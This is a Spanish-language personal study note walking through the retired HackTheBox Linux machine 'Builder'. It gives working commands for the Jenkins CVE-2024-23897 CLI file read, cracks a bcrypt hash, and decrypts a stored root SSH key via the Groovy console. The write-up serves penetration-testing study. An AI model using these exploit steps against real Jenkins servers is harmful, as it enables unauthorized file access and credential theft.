---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Builder"
formato: máquina
leido: 
aliases:
  - HTB Builder
  - Builder
tags:
  - dominio/web
  - plataforma/linux
---

# @htb-builder

## De qué va

Máquina **Builder** de HackTheBox (Linux, Media, retirada). Cadena **web → root**: un **Jenkins 2.441** cae a **CVE-2024-23897** (lectura arbitraria de archivos vía la CLI), que me deja robar el hash de un usuario; crackeado, entro al panel, donde una **credencial SSH de `root` guardada** cierra la máquina.

## Cadena en una línea

`nmap` → `:8080` **Jenkins 2.441** → **CVE-2024-23897** (CLI con expansión de `@archivo`) lee `/etc/passwd`, `/proc/self/environ` (revela Docker) y el `config.xml` del usuario `jennifer` con su hash **bcrypt** → `john` lo rompe (`princess`) → login en Jenkins → en *Credentials* hay una **clave privada SSH de `root`** → la desencripto con `hudson.util.Secret.decrypt` en la consola Groovy (o la uso vía pipeline con SSH Agent) → `ssh root`.

## Reconocimiento

> **Técnica:** [[MOC - Reconocimiento de red]] · [[MOC - Reconocimiento web]]
>
> 1. `nmap -p- -sS --min-rate 3000` + `-sCV` → 22 (SSH) y **8080** (Jetty, *Dashboard [Jenkins]*).
> 2. Sin credenciales para SSH, todo el foco va a Jenkins. El pie de la página de login revela la versión: **2.441**.

^recon

## Foothold — CVE-2024-23897 (lectura arbitraria vía CLI)

> **Técnica:** [[CVE-2024-23897 - Jenkins CLI arbitrary file read]] · [[CWE-200 - Exposure of Sensitive Information to an Unauthorized Actor]]
>
> 1. El parser de la CLI de Jenkins expande un argumento `@ruta` al contenido del archivo. Descargo el cliente del propio server: `wget <IP>:8080/jnlpJars/jenkins-cli.jar`.
> 2. El comando `connect-node` devuelve el contenido completo del archivo en su mensaje de error (mejor que `help`, que se corta):
>    ```bash
>    java -jar jenkins-cli.jar -s 'http://<IP>:8080/' connect-node @/etc/passwd 2>&1 | grep -oP '".*?"'
>    ```
>    Funciona sin auth porque `denyAnonymousReadAccess` está en `false`.
> 3. Leo `/proc/self/environ` → `HOME=/var/jenkins_home` y un `HOSTNAME` aleatorio (corre en **Docker**). Con `HOME` conocido saco `user.txt`.
> 4. Para encontrar el hash replico el entorno en local (`docker run jenkins/jenkins:lts-jdk17`) y descubro la ruta: `users/users.xml` mapea el usuario `jennifer` a su carpeta, y su `config.xml` trae el hash.
>    ```bash
>    java -jar jenkins-cli.jar -s 'http://<IP>:8080' connect-node "@/var/jenkins_home/users/jennifer_*/config.xml"
>    ```
> 5. El hash es `#jbcrypt:$2a$10$...`. **Confirma:** `john --wordlist=rockyou.txt` → `princess`; login `jennifer:princess`.

^foothold

## Root — credencial SSH guardada en Jenkins

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] · [[MOC - Post-explotación]] (credential access en CI)
>
> 1. En *Manage Jenkins → Credentials* hay una credencial `root` que es una **clave privada SSH**.
> 2. **Desencriptado directo:** copio el valor cifrado del `<input>` del formulario (Update → DevTools) y lo paso por la consola de scripts (`/script`):
>    ```groovy
>    println(hudson.util.Secret.decrypt("{AQAAABAA...}"))
>    ```
>    Devuelve la clave en claro.
> 3. **Alternativa (pipeline):** un job *Pipeline* con `sshagent(credentials: ['1'])` ejecuta `ssh root@<IP> "cat /root/.ssh/id_rsa"` desde el propio host.
> 4. **Confirma:** `chmod 600 key; ssh -i key root@<IP>`; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Cracking offline - matriz de referencia]] (bcrypt, modo `john`) · [[Enumeración de privesc Linux - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-builder`)
- [ ] Candidato a zettel: **CVE-2024-23897** — el parser `args4j` de la CLI de Jenkins expande `@ruta` a contenido de archivo → lectura arbitraria no autenticada cuando hay lectura anónima. Enlace naranja arriba.
- [ ] Candidato a fila de matriz: **replicar el servicio en Docker local** para mapear rutas/estructura cuando la lectura arbitraria es ciega — paso transferible del credential hunting.

## Notas

Dos lecciones: una lectura arbitraria de archivos vale tanto como lo que **sepas pedir** (replicar Jenkins en local fue lo que convirtió "leo archivos" en "sé qué archivo tiene el hash"), y **los secretos cifrados de un CI se desencriptan con el propio CI** — Jenkins guarda la clave de su `master.key`, así que teniendo la consola Groovy el cifrado no protege nada.
